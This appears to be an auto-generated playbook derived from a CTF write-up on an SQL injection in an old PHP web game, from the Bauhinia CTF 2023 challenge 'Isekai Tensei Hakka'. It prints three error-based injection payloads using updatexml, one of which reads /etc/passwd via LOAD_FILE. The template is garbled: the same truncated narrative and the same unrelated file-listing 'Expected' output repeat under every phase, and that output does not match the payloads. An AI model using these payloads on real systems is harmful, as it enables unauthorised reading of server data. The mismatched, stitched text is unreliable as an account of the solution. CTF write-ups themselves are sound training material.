# Isekai Tensei Hakka

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-12FCB7CE052A08E2`
> Repository: siunam321/CTF-Writeups
> Original path: Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Bauhinia CTF 2023
**Difficulty:** 

## Description

1 solve / 500 points Author: ozetta Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★

## Concept

1 solve / 500 points Author: ozetta Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★

## Objective

Reproduce the documented solution for Isekai Tensei Hakka and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)

## Tools

python, file

## Phases

### enumeration: Enumeration

Home page: Right off the bat, I saw the bottom-left corner's copyright text: "Online FF Battle - WOG V3 Copyright (C) ETERNAL". After some digging, it seems like this online RPG game (幻想戰爭Online) is dead and no longer be maintained? Anyway, before you login to your character, you have to create a new one first (創造新角色): After created, we can play the RPG game. In this challenge, we can download a file: Hmm... It seems like we downloaded the file is the source code of this online RPG game. After r

Documented artifact:
adds=--+-&f=shop&act=buy&temp_id=0

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:47(HKT)]
└> file isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz 
isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz: gzip compressed data, was "wog3.tar", last modified: Tue Mar  7 03:08:40 2023, max speed, from FAT filesystem (MS-DOS, OS/2, NT), original size modulo 2^32 2115072
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:49(HKT)]
└> tar xf isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:52(HKT)]
└> ls -alh wog3 
total 512K
drwxr-xr-x 7 siunam nam 4.0K Mar  6 22:18 .
drwxr-xr-x 3 siunam nam 4.0K Aug 21 10:58 ..
drwxr-xr-x 2 siunam nam 4.0K May 21  2006 class
drwxr-xr-x 3 siunam nam 4.0K May 21  2006 forum_support
drwxr-xr-x 5 siunam nam 4.0K Feb  6  2009 img
-rwxr-xr-x 1 siunam nam 1.8K May 23  2006 index.htm
drwxr-xr-x 2 siunam nam 4.0K May
...
query_first("select d_id from ".

### enumeration: Enumeration (command 2)

Home page: Right off the bat, I saw the bottom-left corner's copyright text: "Online FF Battle - WOG V3 Copyright (C) ETERNAL". After some digging, it seems like this online RPG game (幻想戰爭Online) is dead and no longer be maintained? Anyway, before you login to your character, you have to create a new one first (創造新角色): After created, we can play the RPG game. In this challenge, we can download a file: Hmm... It seems like we downloaded the file is the source code of this online RPG game. After r

Documented artifact:
adds=1+and+updatexml(null,concat(0x0a,version()),null)--+-&f=shop&act=buy&temp_id=0

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:47(HKT)]
└> file isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz 
isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz: gzip compressed data, was "wog3.tar", last modified: Tue Mar  7 03:08:40 2023, max speed, from FAT filesystem (MS-DOS, OS/2, NT), original size modulo 2^32 2115072
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:49(HKT)]
└> tar xf isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:52(HKT)]
└> ls -alh wog3 
total 512K
drwxr-xr-x 7 siunam nam 4.0K Mar  6 22:18 .
drwxr-xr-x 3 siunam nam 4.0K Aug 21 10:58 ..
drwxr-xr-x 2 siunam nam 4.0K May 21  2006 class
drwxr-xr-x 3 siunam nam 4.0K May 21  2006 forum_support
drwxr-xr-x 5 siunam nam 4.0K Feb  6  2009 img
-rwxr-xr-x 1 siunam nam 1.8K May 23  2006 index.htm
drwxr-xr-x 2 siunam nam 4.0K May
...
query_first("select d_id from ".

### enumeration: Enumeration (command 3)

Home page: Right off the bat, I saw the bottom-left corner's copyright text: "Online FF Battle - WOG V3 Copyright (C) ETERNAL". After some digging, it seems like this online RPG game (幻想戰爭Online) is dead and no longer be maintained? Anyway, before you login to your character, you have to create a new one first (創造新角色): After created, we can play the RPG game. In this challenge, we can download a file: Hmm... It seems like we downloaded the file is the source code of this online RPG game. After r

Documented artifact:
adds=1+and+updatexml(null,concat(0x0a,(select+LOAD_FILE('/etc/passwd'))),null)--+-&f=shop&act=buy&temp_id=0

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:47(HKT)]
└> file isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz 
isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz: gzip compressed data, was "wog3.tar", last modified: Tue Mar  7 03:08:40 2023, max speed, from FAT filesystem (MS-DOS, OS/2, NT), original size modulo 2^32 2115072
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:49(HKT)]
└> tar xf isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:52(HKT)]
└> ls -alh wog3 
total 512K
drwxr-xr-x 7 siunam nam 4.0K Mar  6 22:18 .
drwxr-xr-x 3 siunam nam 4.0K Aug 21 10:58 ..
drwxr-xr-x 2 siunam nam 4.0K May 21  2006 class
drwxr-xr-x 3 siunam nam 4.0K May 21  2006 forum_support
drwxr-xr-x 5 siunam nam 4.0K Feb  6  2009 img
-rwxr-xr-x 1 siunam nam 1.8K May 23  2006 index.htm
drwxr-xr-x 2 siunam nam 4.0K May
...
query_first("select d_id from ".

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
